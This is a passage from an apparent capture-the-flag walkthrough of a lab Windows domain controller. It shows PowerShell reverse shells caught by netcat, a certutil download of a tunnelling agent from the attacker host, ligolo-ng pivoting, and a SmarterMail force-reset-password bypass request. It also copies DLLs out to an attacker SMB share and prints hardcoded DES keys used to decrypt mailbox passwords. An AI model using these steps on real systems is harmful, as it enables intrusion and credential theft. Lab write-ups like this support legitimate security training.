RustHound-CE Enumeration Completed at 10:47:10 on 11/26/26! Happy Graphing!
```

![Dangling Tree screenshot 04](../../assets/images/dangling-tree-04.png)

Anderson have remote access but doesnt  seems to be authenticate with rdp dik why : (

## Port 6600

![Dangling Tree screenshot 05](../../assets/images/dangling-tree-05.png)

we can  login with founded credential ,
![Dangling Tree screenshot 06](../../assets/images/dangling-tree-06.png)

### Shell as andrew

we can setup our burpsuite check for any misconfiguration

```bash
┌──(penguin㉿0X0F)-[~]
└─$ sudo update-alternatives --config java
There are 3 choices for the alternative java (providing /usr/bin/java).

  Selection    Path                                         Priority   Status
------------------------------------------------------------
  0            /usr/lib/jvm/java-25-openjdk-amd64/bin/java   2511      auto mode
  1            /usr/lib/jvm/java-11-openjdk-amd64/bin/java   1111      manual mode
* 2            /usr/lib/jvm/java-21-openjdk-amd64/bin/java   2111      manual mode
  3            /usr/lib/jvm/java-25-openjdk-amd64/bin/java   2511      manual mode

Press <enter> to keep the current choice[*], or type selection number: 0   
update-alternatives: using /usr/lib/jvm/java-25-openjdk-amd64/bin/java to provide /usr/bin/java (java) in auto mode
```
```bash
┌──(penguin㉿0X0F)-[~]
└─$ burpsuite 
[warning] /usr/bin/burpsuite: No JAVA_CMD set for run_java, falling back to JAVA_CMD = java
WARNING: A terminally deprecated method in sun.misc.Unsafe has been called
WARNING: sun.misc.Unsafe::objectFieldOffset has been called by io.opentelemetry.internal.shaded.jctools.util.UnsafeAccess (file:/usr/share/burpsuite/burpsuite.jar)
WARNING: Please consider reporting this to the maintainers of class io.opentelemetry.internal.shaded.jctools.util.UnsafeAccess
WARNING: sun.misc.Unsafe::objectFieldOffset will be removed in a future release
SLF4J(W): No SLF4J providers were found.
SLF4J(W): Defaulting to no-operation (NOP) logger implementation
SLF4J(W): See https://www.slf4j.org/codes.html#noProviders for further details.
WARNING: A restricted method in java.lang.System has been called
WARNING: java.lang.System::load has been called by com.sun.jna.Native in an unnamed module (file:/usr/share/burpsuite/burpsuite.jar)
WARNING: Use --enable-native-access=ALL-UNNAMED to avoid a warning for callers in this module
WARNING: Restricted methods will be blocked in a future release unless native access is enabled
```

on our burp we can edit this script to base64 encoded reverse powershell
![Dangling Tree screenshot 07](../../assets/images/dangling-tree-07.png)

editing with base64 encoded shell : )
![Dangling Tree screenshot 08](../../assets/images/dangling-tree-08.png)
`Terminal 2`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.16.234] from (UNKNOWN) [10.129.218.199] 62975

PS C:\WINDOWS\system32> whoami /all

USER INFORMATION
----------------

User Name               SID                                         
======================= ============================================
danglingtree\anderson.w S-1-5-21-4220238332-57023728-1129110646-2601


GROUP INFORMATION
-----------------

Group Name                                  Type             SID          Attributes                                        
=========================================== ================ ============ ==================================================
Everyone                                    Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access     Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity  Well-known group S-1-18-1     Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State  
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
PS C:\WINDOWS\system32> 
```

Doesnt seems to have any privileges , while checking the 
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.16.234] from (UNKNOWN) [10.129.218.199] 63011

PS C:\WINDOWS\system32> netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       1000
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:443            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       1000
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1224
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:6600           0.0.0.0:0              LISTENING       4520
  TCP    0.0.0.0:6601           0.0.0.0:0              LISTENING       6160
  TCP    0.0.0.0:6602           0.0.0.0:0              LISTENING       6180
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       3672
  TCP    0.0.0.0:17017          0.0.0.0:0              LISTENING       1824
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       804
  TCP    0.0.0.0:49673          0.0.0.0:0              LISTENING       1968
  TCP    0.0.0.0:49676          0.0.0.0:0              LISTENING       2388
  TCP    0.0.0.0:49677          0.0.0.0:0              LISTENING       2684
  TCP    0.0.0.0:49679          0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:49681          0.0.0.0:0              LISTENING       2636
  TCP    0.0.0.0:49688          0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:49689          0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:49696          0.0.0.0:0              LISTENING       928
  TCP    0.0.0.0:49698          0.0.0.0:0              LISTENING       936
  TCP    0.0.0.0:49706          0.0.0.0:0              LISTENING       3700
  TCP    0.0.0.0:49746          0.0.0.0:0              LISTENING       3552
  TCP    0.0.0.0:49760          0.0.0.0:0              LISTENING       3680
  TCP    10.129.218.199:53      0.0.0.0:0              LISTENING       3700
  TCP    10.129.218.199:139     0.0.0.0:0              LISTENING       4
  TCP    10.129.218.199:6600    10.10.16.234:51228     ESTABLISHED     4520
  TCP    10.129.218.199:6600    10.10.16.234:58694     ESTABLISHED     4520
  TCP    10.129.218.199:63011   10.10.16.234:4444      ESTABLISHED     6112
  TCP    127.0.0.1:25           0.0.0.0:0              LISTENING       1824
  TCP    127.0.0.1:53           0.0.0.0:0              LISTENING       3700
  TCP    127.0.0.1:110          0.0.0.0:0              LISTENING       1824
  TCP    127.0.0.1:143          0.0.0.0:0              LISTENING       1824
  TCP    127.0.0.1:587          0.0.0.0:0              LISTENING       1824
  TCP    127.0.0.1:5222         0.0.0.0:0              LISTENING       1824
```

we can see their is smtp and pop3 protocol enabled


while checking the`C$` directory we can see their is an application called smartedMail

```bash
PS C:\> ls


    Directory: C:\


Mode                 LastWriteTime         Length Name                                            
----                 -------------         ------ ----                                            
d-----         3/25/2026  10:40 PM                inetpub                                         
d-----          4/1/2024  12:02 AM                PerfLogs                                        
d-r---         3/25/2026  11:17 PM                Program Files                                   
d-r---         3/25/2026  11:23 PM                Program Files (x86)                             
d-----          4/4/2026   5:57 PM                Shares                                          
d-----         3/26/2026   1:59 PM                SmarterMail                                     
d-r---        11/26/2026   3:05 AM                Users                                           
d-----          8/4/2026   9:13 PM                Windows
```
![Dangling Tree screenshot 09](../../assets/images/dangling-tree-09.png)

> reference - https://portal.smartertools.com/kb/a2838/commonly-used-ports-for-smartermail.aspx

Now we can assure SmarterMail application has been running internally we can use reverse port-forwarding to access the application with ligolo we can transfer the .exe file with certutil

```bash
PS C:\Users\anderson.w\Documents> certutil -urlcache -f http://10.10.16.234/agent.exe agent.exe
****  Online  ****
CertUtil: -URLCache command completed successfully.
PS C:\Users\anderson.w\Documents> ls


    Directory: C:\Users\anderson.w\Documents


Mode                 LastWriteTime         Length Name                                            
----                 -------------         ------ ----                                            
-a----        11/26/2026   3:33 AM        6694400 agent.exe
```

we can setup our ligolo agent to connect back to us
```Powershell
PS C:\Users\anderson.w\Documents> ./agent.exe -connect 10.10.16.234:11601 -ignore-cert
```

we got the connction back and we can setup traffic
```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ ./proxy -selfcert
INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
INFO[0000] Listening on 0.0.0.0:11601                   
INFO[0000] Starting Ligolo-ng Web, API URL is set to: http://127.0.0.1:8082 
WARN[0000] Ligolo-ng API is experimental, and should be running behind a reverse-proxy if publicly exposed. 
    __    _             __                       
   / /   (_)___ _____  / /___        ____  ____ _
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ / 
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /  
        /____/                          /____/   

  Made in France ♥            by @Nicocha30!
  Version: 0.8.2

ligolo-ng » INFO[0723] Agent joined.                                 id=a2dead9e4a50 name="DANGLINGTREE\\anderson.w@dc" remote="10.129.218.199:56239"
WARN[0814] Agent dropped.                                id=a2dead9e4a50 name="DANGLINGTREE\\anderson.w@dc" remote="10.129.218.199:56239"
ligolo-ng » 
ligolo-ng » session
error: no sessions available
ligolo-ng » INFO[0971] Agent joined.                                 id=a2dead9e4a50 name="DANGLINGTREE\\anderson.w@dc" remote="10.129.218.199:56259"
INFO[0971] Recovered an agent: DANGLINGTREE\anderson.w@dc 
ligolo-ng » 
ligolo-ng » session
? Specify a session : 1 - DANGLINGTREE\anderson.w@dc - 10.129.218.199:56259 - a2dead9e4a50
[Agent : DANGLINGTREE\anderson.w@dc] » start
INFO[0975] Starting tunnel to DANGLINGTREE\anderson.w@dc (a2dead9e4a50) 
[Agent : DANGLINGTREE\anderson.w@dc] » WARN[1394] Lost tunnel connection with agent DANGLINGTREE\anderson.w@dc (a2dead9e4a50)! 
WARN[1394] Agent dropped.                                id=a2dead9e4a50 name="DANGLINGTREE\\anderson.w@dc" remote="10.129.218.199:56259"
[Agent : DANGLINGTREE\anderson.w@dc] » 
ligolo-ng » session
error: no sessions available
ligolo-ng » sessionINFO[3202] Agent joined.                                 id=a2dead9e4a50 name="DANGLINGTREE\\anderson.w@dc" remote="10.129.218.199:56369"
INFO[3202] Recovered an agent: DANGLINGTREE\anderson.w@dc 
INFO[3202] Starting tunnel to DANGLINGTREE\anderson.w@dc (a2dead9e4a50) 
ligolo-ng » session
? Specify a session : 1 - DANGLINGTREE\anderson.w@dc - 10.129.218.199:56369 - a2dead9e4a50
[Agent : DANGLINGTREE\anderson.w@dc] » starrt
error: unknown command, try 'help'
[Agent : DANGLINGTREE\anderson.w@dc] » start
error: already running
[Agent : DANGLINGTREE\anderson.w@dc] »
```

setting the reverse loopback
```bash
┌──(penguin㉿0X0F)-[~/ligolo]
└─$ sudo ip route add 240.0.0.1/32 dev ligolo
[sudo] password for penguin: 
```

Successfully we can access Smarter Mail `GUI`
![Dangling Tree screenshot 10](../../assets/images/dangling-tree-10.png)

on burp we can do authentication bypass ![Dangling Tree screenshot 11](../../assets/images/dangling-tree-11.png)

> Reference - https://nvd.nist.gov/vuln/detail/cve-2026-23760

as we can from the above screenshot it return error login but we can try to authenticate with different users we collect before : ) and we got hit as svc_mail
![Dangling Tree screenshot 12](../../assets/images/dangling-tree-12.png)

the post request i used to change the password of the user
```HTTP
POST /api/v1/auth/force-reset-password HTTP/1.1
Host: 240.0.0.1:17017
Pragma: no-cache
Cache-Control: no-cache
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Type: application/json
Content-Length: 148

{"IsSysAdmin":"true",
"OldPassword":"watever",
"Username":"svc_mail",
"NewPassword":"NewPassword123!",
"ConfirmPassword": "NewPassword123!"}
```

Now we can authenticate as the `svc_mail` user 
![Dangling Tree screenshot 13](../../assets/images/dangling-tree-13.png)



![Dangling Tree screenshot 14](../../assets/images/dangling-tree-14.png)
now we can use reverse power-shell  command from rev shell to get back to listener on port 4445
```
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ rlwrap nc -lvnp 4445
listening on [any] 4445 ...
connect to [10.10.16.234] from (UNKNOWN) [10.129.219.150] 54806

PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service\Settings> 
PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service\Settings> whoami /all

USER INFORMATION
----------------

User Name             SID                                         
===================== ============================================
danglingtree\svc_mail S-1-5-21-4220238332-57023728-1129110646-1110


GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes                                        
========================================== ================ ============ ==================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Certificate Service DCOM Access    Alias            S-1-5-32-574 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554 Group used for deny only                          
NT AUTHORITY\INTERACTIVE                   Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
LOCAL                                      Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1     Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192                                                    


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeMachineAccountPrivilege     Add workstations to domain     Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service\Settings> 
```

Found an backup file which reaveales other usernames
```bash
PS C:\SmarterMail\Domains\danglingtree.htb.bak> cd  Users
PS C:\SmarterMail\Domains\danglingtree.htb.bak\Users> LS


    Directory: C:\SmarterMail\Domains\danglingtree.htb.bak\Users


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         3/26/2026   2:02 PM                amelia.r                                                             
d-----         3/26/2026   2:00 PM                emma.s                                                               
d-----         3/26/2026   2:01 PM                liam.m                                                               
d-----         3/26/2026   2:20 PM                noah.b                                                               
d-----         3/26/2026   2:01 PM                oliver.t                                                             
d-----         3/26/2026   2:01 PM                sophia.k                                                             
d-----         3/26/2026   2:00 PM                svc_mail                                                             


PS C:\SmarterMail\Domains\danglingtree.htb.bak\Users> 
```

we can start with noah as he was one of the authenticated users in the host
![Dangling Tree screenshot 15](../../assets/images/dangling-tree-15.png)

we can use linux pretty print to read better by saving it on our file
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ cat noah.b | jq | grep 'pass'
    "app_passwords": [],
    "bypass_greylist": false,
    "bypassed_trusted_senders": [],
      "password_protected": false,
      "scheduling_password": "",
    "is_password_expired": false,
    "is_password_locked": false,
    "is_password_violation_grace_period_expired": false,
    "is_password_compliant": 0,
    "password_encrypted": "66e7ppLOBF7UdzDv7zK6MJ1rmyUb1Cby",
    "password_expiration_last_notification": -1,
    "password_last_change_utc": "2026-03-26T21:19:49.1311428Z",
    "password_violation_last_notification": -1,
    "password_expired_manually": false,
    "temp_password_expires_utc": "2026-03-26T14:19:49.1305829-07:00",
```

we would be start copying the this two `.dll` files from the SmartMail service  using impacket-smberserver to share the files
```Powershell
PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service> copy-item SmarterMail.Standard.dll C:\Users\Public\
PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service> ls C:\Users\Public\


    Directory: C:\Users\Public


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-r---         3/25/2026  10:16 PM                Documents                                                            
d-r---          4/1/2024  12:02 AM                Downloads                                                            
d-r---          4/1/2024  12:02 AM                Music                                                                
d-r---          4/1/2024  12:02 AM                Pictures                                                             
d-r---          4/1/2024  12:02 AM                Videos                                                               
-a----        11/26/2026   7:26 PM          12169 20261126192631_forest.zip                                            
-a----        11/26/2026   7:47 PM       26757151 Certipy.exe                                                          
-a----        11/26/2026   7:26 PM           9735 N2UzZWVkOTAtYzVjOC00NTRhLWI3NzAtM2ExMDQ1MWYzYjJk.bin                 
-a----        11/26/2026   7:24 PM        1046528 SharpHound.exe                                                       
-a----          1/8/2026   2:27 PM       36341248 SmarterMail.Standard.dll                                             


PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service> copy-item BouncyCastle.Cryptography.dll C:\Users\Public\
PS C:\Program Files (x86)\SmarterTools\SmarterMail\Service> cd C:\Users\Public\
PS C:\Users\Public> ls


    Directory: C:\Users\Public


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-r---         3/25/2026  10:16 PM                Documents                                                            
d-r---          4/1/2024  12:02 AM                Downloads                                                            
d-r---          4/1/2024  12:02 AM                Music                                                                
d-r---          4/1/2024  12:02 AM                Pictures                                                             
d-r---          4/1/2024  12:02 AM                Videos                                                               
-a----        11/26/2026   7:26 PM          12169 20261126192631_forest.zip                                            
-a----          2/6/2025  10:15 PM        4870808 BouncyCastle.Cryptography.dll                                        
-a----        11/26/2026   7:47 PM       26757151 Certipy.exe                                                          
-a----        11/26/2026   7:26 PM           9735 N2UzZWVkOTAtYzVjOC00NTRhLWI3NzAtM2ExMDQ1MWYzYjJk.bin                 
-a----        11/26/2026   7:24 PM        1046528 SharpHound.exe                                                       
-a----          1/8/2026   2:27 PM       36341248 SmarterMail.Standard.dll                                             


PS C:\Users\Public> copy C:\Users\Public\BouncyCastle.Cryptography.dll  \\10.10.16.234\share\
PS C:\Users\Public> copy C:\Users\Public\SmarterMail.Standard.dll  \\10.10.16.234\share\
```
Smb Server
`Terminal -2`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Dangling_tree]
└─$ impacket-smbserver share . -smb2support -username penguin -password penguin123
```

After that we can open the both file in dnspy with wine
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack]
└─$ wine dnSpy.exe
01c0:err:winediag:ntlm_check_version ntlm_auth was not found. Make sure that ntlm_auth >= 3.0.25 is in your path. Usually, you can find it in the winbind package of your distribution.
01c0:err:ntlm:ntlm_LsaApInitializePackage no NTLM support, expect problems
015c:err:ole:get_typeinfo_for_iid Failed to load typelib for {618736e0-3c3d-11cf-810c-00aa00389b71}, but it should be there.
015c:err:ole:marshal_object Failed to create an IRpcStubBuffer from IPSFactory for {618736e0-3c3d-11cf-810c-00aa00389b71} with error 0x80029c4a
015c:err:ole:StdMarshalImpl_MarshalInterface Failed to create ifstub, hr 0x80029c4a
015c:err:ole:CoMarshalInterface Failed to marshal the interface {618736e0-3c3d-11cf-810c-00aa00389b71}, hr 0x80029c4a
015c:err:ole:get_typeinfo_for_iid Failed to load typelib for {618736e0-3c3d-11cf-810c-00aa00389b71}, but it should be there.
015c:err:ole:marshal_object Failed to create an IRpcStubBuffer from IPSFactory for {618736e0-3c3d-11cf-810c-00aa00389b71} with error 0x80029c4a
015c:err:ole:StdMarshalImpl_MarshalInterface Failed to create ifstub, hr 0x80029c4a
015c:err:ole:CoMarshalInterface Failed to marshal the interface {618736e0-3c3d-11cf-810c-00aa00389b71}, hr 0x80029c4a
```

and import the file to dnspy
![Dangling Tree screenshot 16](../../assets/images/dangling-tree-16.png)

finallly hours of checking and filtering found and an key 
![Dangling Tree screenshot 17](../../assets/images/dangling-tree-17.png)

also on the `SmarterMail.Standard.Utilities` i found anthor key which we can use to decrypt the encryption of noah

```C#
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Security.Cryptography;
using System.Text;
using Microsoft.AspNetCore.Identity;
using Microsoft.Extensions.Options;

namespace SmarterMail.Standard.Utilities
{
	// Token: 0x0200005B RID: 91
	[NullableContext(1)]
	[Nullable(0)]
	public class CryptographyHelper
	{
		// Token: 0x060001F5 RID: 501 RVA: 0x000075A4 File Offset: 0x000057A4
		public CryptographyHelper(int methodIn)
		{
			this.Method = methodIn;
			this.Coder = ((this.Method == 0) ? DES.Create() : RC2.Create());
		}

		// Token: 0x060001F6 RID: 502 RVA: 0x00007632 File Offset: 0x00005832
		public void SetKey(string key, [Nullable(2)] byte[] salt = null)
		{
			this.InternalSetKey(key, null);
		}

		// Token: 0x060001F7 RID: 503 RVA: 0x0000763C File Offset: 0x0000583C
		public void SetKey(byte[] keyIn, byte[] ivIn)
		{
			int num;
			if (this.Method == 0)
			{
				num = 8;
			}
			else
			{
				num = 5;
			}
			this.Key = new byte[num];
			this.IV = new byte[num];
			Array.Copy(keyIn, 0, this.Key, 0, num);
			Array.Copy(ivIn, 0, this.IV, 0, num);
		}

		// Token: 0x060001F8 RID: 504 RVA: 0x00007690 File Offset: 0x00005890
		private void InternalSetKey(string key, [Nullable(2)] byte[] salt = null)
		{
			if (this.Method == 0 && salt == null && key == "@7d5fd09%a842^e83e!dc9f6")
			{
				this.Key = this.keymap1.Item1;
				this.IV = this.keymap1.Item2;
				return;
			}
			if (this.Method == 0 && salt == null && key == "a3oij89FF!apoife")
			{
				this.Key = this.keymap2.Item1;
				this.IV = this.keymap2.Item2;
				return;
			}
			int num;
			if (this.Method == 0)
			{
				num = 8;
			}
			else
			{
				num = 5;
			}
			if (salt == null)
			{
				salt = new byte[] { 155, 26, 93, 86 };
			}
			PasswordDeriveBytes passwordDeriveBytes = new PasswordDeriveBytes(key, salt);
			this.Key = passwordDeriveBytes.GetBytes(num);
			this.IV = passwordDeriveBytes.GetBytes(num);
		}

		// Token: 0x060001F9 RID: 505 RVA: 0x00007759 File Offset: 0x00005959
		public void SetKey(ref Random rnd)
		{
			this.InternalSetKey(rnd);
		}

		// Token: 0x060001FA RID: 506 RVA: 0x00007764 File Offset: 0x00005964
		private void InternalSetKey(Random rnd)
		{
			int num;
			if (this.Method == 0)
			{
				num = 8;
			}
			else
			{
				num = 5;
			}
			this.Key = new byte[num];
			this.IV = new byte[num];
			rnd.NextBytes(this.Key);
			rnd.NextBytes(this.IV);
		}

		// Token: 0x060001FB RID: 507 RVA: 0x000077B0 File Offset: 0x000059B0
		public string EncodeToBase64(string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			byte[] bytes = Encoding.UTF8.GetBytes(val);
			return Convert.ToBase64String(this.Encode(bytes));
		}

		// Token: 0x060001FC RID: 508 RVA: 0x000077E0 File Offset: 0x000059E0
		public string DecodeFromBase64(string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			string text;
			try
			{
				byte[] array = Convert.FromBase64String(val);
				byte[] array2 = this.Decode(array);
				text = Encoding.UTF8.GetString(array2);
			}
			catch (Exception)
			{
				text = val;
			}
			return text;
		}

		// Token: 0x060001FD RID: 509 RVA: 0x0000782C File Offset: 0x00005A2C
		public static string EncodeToBase64(int method, int key, string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			CryptographyHelper cryptographyHelper = new CryptographyHelper(method);
			Random random = new Random(key);
			cryptographyHelper.SetKey(ref random);
			return cryptographyHelper.EncodeToBase64(val);
		}

		// Token: 0x060001FE RID: 510 RVA: 0x00007860 File Offset: 0x00005A60
		public static string DecodeFromBase64(int method, int key, string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			CryptographyHelper cryptographyHelper = new CryptographyHelper(method);
			Random random = new Random(key);
			cryptographyHelper.SetKey(ref random);
			return cryptographyHelper.DecodeFromBase64(val);
		}

		// Token: 0x060001FF RID: 511 RVA: 0x00007892 File Offset: 0x00005A92
		public static string EncodeToBase64(int method, string key, string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			CryptographyHelper cryptographyHelper = new CryptographyHelper(method);
			cryptographyHelper.SetKey(key, null);
			return cryptographyHelper.EncodeToBase64(val);
		}

		// Token: 0x06000200 RID: 512 RVA: 0x000078B2 File Offset: 0x00005AB2
		public static string DecodeFromBase64(int method, string key, string val)
		{
			if (string.IsNullOrEmpty(val))
			{
				return val;
			}
			CryptographyHelper cryptographyHelper = new CryptographyHelper(method);
			cryptographyHelper.SetKey(key, null);
			return cryptographyHelper.DecodeFromBase64(val);
		}

		// Token: 0x06000201 RID: 513 RVA: 0x000078D4 File Offset: 0x00005AD4
		public byte[] Encode(byte[] buf)
		{
			byte[] array;
			using (ICryptoTransform cryptoTransform = this.Coder.CreateEncryptor(this.Key, this.IV))
			{
				array = this.PassThrough(buf, cryptoTransform);
			}
			return array;
		}

		// Token: 0x06000202 RID: 514 RVA: 0x00007920 File Offset: 0x00005B20
		public byte[] Decode(byte[] buf)
		{
			byte[] array;
			using (ICryptoTransform cryptoTransform = this.Coder.CreateDecryptor(this.Key, this.IV))
			{
				array = this.PassThrough(buf, cryptoTransform);
			}
			return array;
		}

		// Token: 0x06000203 RID: 515 RVA: 0x0000796C File Offset: 0x00005B6C
		private byte[] PassThrough(byte[] buf, ICryptoTransform transformation)
		{
			byte[] array2;
			using (MemoryStream memoryStream = new MemoryStream())
			{
				using (CryptoStream cryptoStream = new CryptoStream(memoryStream, transformation, CryptoStreamMode.Write))
				{
					cryptoStream.Write(buf, 0, buf.Length);
					cryptoStream.FlushFinalBlock();
					memoryStream.Seek(0L, 0);
					byte[] array = new byte[memoryStream.Length];
					memoryStream.Read(array, 0, (int)memoryStream.Length);
					array2 = array;
				}
			}
			return array2;
		}

		// Token: 0x06000204 RID: 516 RVA: 0x000079F8 File Offset: 0x00005BF8
		public static string HashPassword(string pw)
		{
			return CryptographyHelper.HashPassword<object>(null, pw);
		}

		// Token: 0x06000205 RID: 517 RVA: 0x00007A01 File Offset: 0x00005C01
		public static string HashPassword<TUser>(TUser usr, string pw) where TUser : class
		{
			if (string.IsNullOrEmpty(pw))
			{
				throw new Exception("Error, password is null");
			}
			return new PasswordHasher<TUser>(Options.Create<PasswordHasherOptions>(new PasswordHasherOptions
			{
				CompatibilityMode = 0
			})).HashPassword(usr, pw);
		}

		// Token: 0x06000206 RID: 518 RVA: 0x00007A33 File Offset: 0x00005C33
		public static PasswordVerificationResult VerifyHashedPassword<TUser>(TUser usr, string pw, string hashedPw) where TUser : class
		{
			if (string.IsNullOrEmpty(pw) || string.IsNullOrEmpty(hashedPw))
			{
				throw new Exception("Error, invalid inputs");
			}
			return new PasswordHasher<TUser>(Options.Create<PasswordHasherOptions>(new PasswordHasherOptions
			{
				CompatibilityMode = 0
			})).VerifyHashedPassword(usr, hashedPw, pw);
		}

		// Token: 0x04000258 RID: 600
		[TupleElementNames(new string[] { "key", "iv" })]
		[Nullable(new byte[] { 0, 1, 1 })]
		private readonly ValueTuple<byte[], byte[]> keymap1 = new ValueTuple<byte[], byte[]>(new byte[] { 125, 113, 232, 233, 160, 34, 123, 208 }, new byte[] { 224, 222, 8, 14, 29, 138, 139, 223 });

		// Token: 0x04000259 RID: 601
		[TupleElementNames(new string[] { "key", "iv" })]
		[Nullable(new byte[] { 0, 1, 1 })]
		private readonly ValueTuple<byte[], byte[]> keymap2 = new ValueTuple<byte[], byte[]>(new byte[] { 180, 63, 132, 209, 16, 180, 233, 145 }, new byte[] { 1, 216, 174, 230, 73, 173, 146, 39 });

		// Token: 0x0400025A RID: 602
		private SymmetricAlgorithm Coder;

		// Token: 0x0400025B RID: 603
		[Nullable(2)]
		private byte[] IV;

		// Token: 0x0400025C RID: 604
		[Nullable(2)]
		private byte[] Key;

		// Token: 0x0400025D RID: 605
		protected int Method;
	}
}
```

 SmarterMail stores mailbox passwords as reversible DES-CBC ciphertext. The key and IV are hardcoded in `SmarterMail.Standard.Utilities.CryptographyHelper` (`keymap2`), reachable by reading the decompiled DLL. All mailboxes on all installs share the same key → one decryptor unlocks the lot.

then i requested the claude to build me an decryption with the 2 keys we founded
```Python
└─$ cat sm_decrypt.py 
#!/usr/bin/env python3
"""
SmarterMail password decryptor
Reverses SmarterMail.Standard.Utilities.CryptographyHelper.DecodeFromBase64
when called with method=0 (DES) and one of the hardcoded magic keys.
"""

from base64 import b64decode
from Crypto.Cipher import DES
from Crypto.Util.Padding import unpad

# Hardcoded keymaps from SmarterMail.Standard.dll::CryptographyHelper
